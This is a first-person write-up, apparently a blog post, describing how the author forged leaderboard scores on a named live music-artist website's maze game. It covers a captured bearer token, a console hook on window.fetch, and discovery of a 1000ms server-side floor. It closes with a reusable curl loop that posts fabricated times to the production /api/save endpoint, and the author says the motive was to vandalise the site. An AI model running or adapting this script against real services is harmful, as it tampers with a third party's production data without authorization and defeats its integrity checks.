# 🍇 Exploiting Trust-Boundary Gaps in Nettspend's Next App
***cc. appeal2heaven***

![nettspend](https://external-content.duckduckgo.com/iu/?u=https%3A%2F%2Ftr.rbxcdn.com%2F180DAY-8c8077dfe023d21385d6efa364d8af81%2F420%2F420%2FHat%2FWebp%2FnoFilter&f=1&nofb=1&ipt=d54613dc8c031e333fba7121a1ecd444b0608504cc722352a9026a92b88f4889)

## Abstract

This research documents the systematic identification and exploitation of architectural vulnerabilities within Nettspend's web application. By leveraging insecure message-passing protocols between the game’s rendering iframe and the parent Next.js environment, I have successfully bypassed all physical game mechanics to achieve a "Perfect Run" state. The study concludes with the successful injection of forged high-precision temporal data into the production Firebase backend, establishing a definitive "Sanity Floor" for the application's anti-cheat heuristics at exactly $1,000\text{ms}$.

---

## Introduction

The motivation for this research was simple: Nettspend put a game on his website, and therefore, it had to be broken.

The game is a maze-based challenge hosted at `earlylifecrisis.com`, presenting a classic black box security model. To a standard user, the goal is to navigate a cursor through a series of increasingly difficult phases. 

The game sucks and I wanted to fuck with Nettspend's website so I cheated my score and plastered my own name and website on the leaderboard.

---

## The Reverse Engineering Workflow

### Step 1: Recon

- **Discovery:** Inspected Network headers and found `X-Vercel-Id` and `Firebase` auth calls.

- **Insight:** The app uses **Next.js** for the frontend/API and **Firebase** for the database and authentication.

- **The Key:** Extracted the **JSON Web Token** from the `Authorization: Bearer` header in a legitimate `/api/user` call.

### Step 2: Static Analysis

- **Discovery:** Scoured `_next/static/chunks/` to find the game logic.

- **Insight:** Found a `window.addEventListener("message", ...)` listener. This proved the game runs in an **iframe** and communicates via `postMessage`.

- **Code Found:**

```javascript
// The source logic that builds the request
let i = { name: t.name, time: a, phase: s };
fetch("/api/save", { method: "POST", body: JSON.stringify(i), ... });
```

### Step 3: Dynamic Analysis

- **Discovery:** Used the browser console to override `window.fetch` and catch the real data format during a win:

```javascript
const originalFetch = window.fetch;

window.fetch = async (...args) => {
	if (args[0].includes('/api/save')) {
		console.log("CAUGHT THE PAYLOAD:");
		console.log(JSON.parse(args[1].body));
		console.log("Headers:", args[1].headers);
	}
	return originalFetch(...args);
};
```

- **Pwned:** Confirmed the payload requires `name`, `time` (high-precision float), and `phase` (integer).

### Step 4: Exploitation

- **Discovery:** Attempted to bypass the game by sending cURL requests directly to the API.

- **Constraint Found:** Discovered a **Sanity Floor** (Anti-Cheat). Any `time` < `1000ms` returned `Invalid input`.

- **Final Hack:** Injected a perfect legal time (just over 1000ms) across all 7 game phases. 

---

## The Final Script

This script automates the injection of high precision "perfect" scores while respecting the server's validation rules. More iterations would likely find the closest float to the basement.


```shell
TOKEN="YOUR_NEW_TOKEN_HERE"
PLAYER_NAME="YOUR_NAME"

for p in {1..7}; do
# generate a time just slightly above the 1000ms floor
TIME="1000.$(($RANDOM % 999999))"
echo "Injecting Phase $p with time: $TIME..."
# replay the POST request directly to the backend API
# bypassing the game engine and the UI entirely
curl -s -X POST https://www.earlylifecrisis.com/api/save \
	-H "Authorization: Bearer $TOKEN" \
	-H "Content-Type: application/json" \
	-d "{\"name\":\"$PLAYER_NAME\",\"time\":$TIME,\"phase\":$p}"
	echo -e "\n--- Injection Complete for Phase $p ---"
	# small delay to avoid basic rate limits
	sleep 1
done
```
---